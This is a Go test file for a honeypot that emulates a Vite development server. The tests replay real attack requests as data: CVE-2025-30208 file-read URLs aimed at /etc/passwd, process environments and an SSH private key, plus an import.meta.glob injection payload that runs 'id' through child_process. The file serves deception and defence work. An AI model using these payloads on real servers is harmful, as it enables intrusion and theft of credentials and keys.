package vite

import (
	"io/fs"
	"net/http"
	"net/http/httptest"
	"strconv"
	"strings"
	"testing"
	"time"

	"github.com/tstromberg/confuSSHion/pkg/vfs"
	"github.com/tstromberg/confuSSHion/pkg/webapp"
)

func testApp() *App {
	return New(&Install{
		Started: time.Now().Add(-time.Hour), Hostname: "gpu-01", Title: "GPU Fleet Dashboard", Name: "fleet-dash",
		Dir: "/home/mchen/fleet-dash", Node: "/usr/bin/node", Account: webapp.Account{Name: "mchen", UID: 1002, GID: 1002}, PID: 2211, PPID: 2190,
	})
}

type recorder struct{ runs []string }

func (r *recorder) run(method, user, cmd string) (stdout, stderr string) {
	r.runs = append(r.runs, method+"|"+user+"|"+cmd)
	if strings.Contains(cmd, "/missing") {
		return "", "cat: /missing: No such file or directory\n"
	}
	if cmd == "" {
		return "", ""
	}
	return "out<" + cmd + ">", ""
}

func get(a *App, rec *recorder, target string) webapp.Response {
	r := httptest.NewRequest(http.MethodGet, target, http.NoBody)
	r.Header.Set("Accept", "*/*")
	return a.Respond(r, nil, rec.run)
}

// seededApp returns testApp installed in a persona, whose shell reads its files.
func seededApp() *App {
	a := testApp()
	a.Seed(map[string]*vfs.Node{"/": {Mode: fs.ModeDir | 0o755}}, time.Now().AddDate(0, 0, -20))
	return a
}

func TestFS(t *testing.T) {
	a, rec := seededApp(), &recorder{}
	if r := get(a, rec, "/@fs/etc/passwd"); r.Status != http.StatusForbidden || !strings.Contains(string(r.Body), "outside of Vite serving allow list") {
		t.Errorf("plain /@fs = %d %q", r.Status, r.Body)
	}
	if len(rec.runs) != 0 {
		t.Errorf("refused read ran %q", rec.runs)
	}
	for _, target := range []string{"/@fs/proc/self/environ?raw??", "/@fs/etc/passwd?import&raw??"} {
		rec.runs = nil
		r := get(a, rec, target)
		path := strings.TrimPrefix(target[:strings.IndexByte(target, '?')], "/@fs")
		path = strings.Replace(path, "/proc/self/", "/proc/2211/", 1) // node's own process
		if want := `export default "out<cat -- '` + path + `'>"`; r.Status != http.StatusOK || string(r.Body) != want ||
			r.Header.Get("Content-Type") != "text/javascript" {
			t.Errorf("%s = %d %q, want %q", target, r.Status, r.Body, want)
		}
		if len(rec.runs) != 1 || !strings.HasPrefix(rec.runs[0], "vite-fs|mchen|cat -- ") {
			t.Errorf("%s ran %q", target, rec.runs)
		}
	}
	rec.runs = nil
	get(a, rec, "/@fs/proc/self/environ?raw??")
	if len(rec.runs) != 1 || rec.runs[0] != "vite-fs|mchen|cat -- '/proc/2211/environ'" {
		t.Errorf("/proc/self read ran %q, want node's own /proc/2211", rec.runs)
	}
	if r := get(a, rec, "/@fs/missing?raw??"); r.Status != http.StatusNotFound {
		t.Errorf("missing file = %d", r.Status)
	}
	// A request from inside the persona reads nothing.
	if r := a.Respond(httptest.NewRequest(http.MethodGet, "/@fs/etc/passwd?raw??", http.NoBody), nil, nil); r.Status != http.StatusNotFound {
		t.Errorf("local read = %d", r.Status)
	}
}

// TestFSUnseeded replays CVE-2025-30208 reads against a dev server no
// persona was seeded with, as on a host that answers the probe without
// running vite: its own files come from memory, anything else from the shell.
func TestFSUnseeded(t *testing.T) {
	a, rec := testApp(), &recorder{}
	r := get(a, rec, "/@fs/proc/self/environ?raw??")
	if body := string(r.Body); r.Status != http.StatusOK || !strings.HasPrefix(body, `export default "SHELL=/bin/bash\u0000`) ||
		!strings.Contains(body, `npm_lifecycle_event=dev\u0000`) || !strings.Contains(body, "PWD=/home/mchen/fleet-dash") {
		t.Errorf("environ = %d %q", r.Status, body)
	}
	if len(rec.runs) != 1 || rec.runs[0] != "vite-fs|mchen|" {
		t.Errorf("environ ran %q, want only a recorded read", rec.runs)
	}
	for target, want := range map[string]string{
		"/@fs/proc/self/cmdline?raw??":                `"/usr/bin/node\u0000/home/mchen/fleet-dash/node_modules/.bin/vite\u0000--host\u0000"`,
		"/@fs/home/mchen/fleet-dash/.env.local?raw??": "VITE_API_TOKEN=",
		"/@fs/proc/2211/cwd/package.json?raw??":       `\"name\": \"fleet-dash\"`,
		"/@fs/home/mchen/fleet-dash/package.json":     `\"dev\": \"vite --host\"`, // inside the allow list
	} {
		if r := get(a, rec, target); r.Status != http.StatusOK || !strings.Contains(string(r.Body), want) {
			t.Errorf("%s = %d %q, want %q", target, r.Status, r.Body, want)
		}
	}
	for _, target := range []string{"/@fs/proc/self/maps?raw??", "/@fs/proc/self?raw??"} {
		if r := get(a, rec, target); r.Status != http.StatusNotFound {
			t.Errorf("%s = %d, want 404", target, r.Status)
		}
	}
	rec.runs = nil
	for target, cmd := range map[string]string{
		"/@fs/etc/passwd?raw??":             "cat -- '/etc/passwd'",
		"/@fs/proc/self/exe?raw??":          "cat -- '/usr/bin/node'", // a link out of /proc/PID
		"/@fs/proc/1/environ?raw??":         "cat -- '/proc/1/environ'",
		"/@fs/home/mchen/.ssh/id_rsa?raw??": "cat -- '/home/mchen/.ssh/id_rsa'",
	} {
		rec.runs = nil
		get(a, rec, target)
		if len(rec.runs) != 1 || rec.runs[0] != "vite-fs|mchen|"+cmd {
			t.Errorf("%s ran %q, want %q", target, rec.runs, cmd)
		}
	}
}

// TestGlobInjection replays the import.meta.glob probe scanners send through
// the externalized-module id, and a follow-up that runs a command.
func TestGlobInjection(t *testing.T) {
	a, rec := testApp(), &recorder{}
	if r := get(a, rec, "/@id/__vite-browser-external:fs"); r.Status != http.StatusOK ||
		!strings.Contains(string(r.Body), `Module "fs" has been externalized for browser compatibility`) || len(rec.runs) != 0 {
		t.Errorf("external fs = %d %q, ran %q", r.Status, r.Body, rec.runs)
	}
	probe := "/@id/__vite-browser-external:%60)%3B%7D%7D)%3Bimport.meta.glob(%27a%27,%7B%5B%60$%7B%7BtoString:Function%60return%22V0%22+%22_HIT%22%60%7D%7D%60%5D:1%7D)%3B" +
		"var%20z=new%20Proxy(%7B%7D,%7Bget(_,k)%7Bthrow%20new%20Error(%60?import"
	r := get(a, rec, probe)
	if r.Status != http.StatusInternalServerError || !strings.Contains(string(r.Body), `Unknown glob option \"V0_HIT\"`) {
		t.Errorf("probe = %d %q", r.Status, r.Body)
	}
	if len(rec.runs) != 1 || rec.runs[0] != "vite-glob|mchen|" {
		t.Errorf("probe ran %q", rec.runs)
	}
	rec.runs = nil
	exploit := "/@id/__vite-browser-external:%60)%3Bimport.meta.glob('a',%7B%5B%60$%7B%7BtoString:Function%60return%20process.mainModule.require('child_process').execSync('id').toString()%60%7D%7D%60%5D:1%7D)%3B(%60"
	r = get(a, rec, exploit)
	if len(rec.runs) != 1 || rec.runs[0] != "vite-glob|mchen|id" {
		t.Errorf("exploit ran %q", rec.runs)
	}
	if want := `Unknown glob option \"out\u003cid\u003e\"`; r.Status != http.StatusInternalServerError || !strings.Contains(string(r.Body), want) {
		t.Errorf("exploit = %d %q, want output %s in the error", r.Status, r.Body, want)
	}
}

func TestPagesAndMethods(t *testing.T) {
	a, rec := testApp(), &recorder{}
	if r := get(a, rec, "/"); r.Status != http.StatusOK || !strings.Contains(string(r.Body), `<script type="module" src="/@vite/client">`) {
		t.Errorf("GET / = %d %q", r.Status, r.Body)
	}
	if r := get(a, rec, "/@vite/client"); r.Status != http.StatusOK || !strings.HasPrefix(string(r.Body), `import "/node_modules/vite/dist/client/env.mjs";`) {
		t.Errorf("client = %d", r.Status)
	}
	r := httptest.NewRequest(http.MethodPost, "/_next/mcp", strings.NewReader("{}"))
	if w := a.Respond(r, nil, rec.run); w.Status != http.StatusNotFound || !strings.Contains(string(w.Body), "Cannot POST /_next/mcp") {
		t.Errorf("POST = %d %q", w.Status, w.Body)
	}
}

func TestTransformErrorHeaders(t *testing.T) {
	a := testApp()
	r := httptest.NewRequest(http.MethodGet, "/src/main.js", http.NoBody)
	w := httptest.NewRecorder()
	webapp.Write(w, r, a.transformError("/src/main.js", "Transform failed"))
	if w.Code != http.StatusInternalServerError || !strings.Contains(w.Body.String(), "Transform failed") {
		t.Fatalf("transform error = %d %q", w.Code, w.Body.String())
	}
	header := w.Result().Header
	for _, name := range []string{"ETag", "Cache-Control", "Content-Type"} {
		if got := header.Get(name); got != "" {
			t.Errorf("transform error sent %s: %q", name, got)
		}
	}
	if got, want := header.Get("Content-Length"), strconv.Itoa(w.Body.Len()); got != want {
		t.Errorf("Content-Length = %q, want %q", got, want)
	}
}

func TestSeed(t *testing.T) {
	a := testApp()
	nodes := map[string]*vfs.Node{
		"/":           {Mode: fs.ModeDir | 0o755},
		"/home":       {Mode: fs.ModeDir | 0o755},
		"/home/mchen": {Mode: fs.ModeDir | 0o750, Owner: "mchen", Group: "mchen"},
	}
	a.Seed(nodes, time.Now().AddDate(0, 0, -20))
	for _, p := range []string{"/home/mchen/fleet-dash/package.json", "/home/mchen/fleet-dash/.env.local", "/home/mchen/fleet-dash/node_modules/vite/package.json"} {
		n, ok := nodes[p]
		if !ok || n.Owner != "mchen" {
			t.Errorf("%s = %+v", p, n)
		}
	}
	if n := nodes["/home/mchen/fleet-dash/node_modules/vite/package.json"]; n == nil || !strings.Contains(string(n.Data), `"version": "`+Version+`"`) {
		t.Errorf("vite package.json = %+v", n)
	}
}
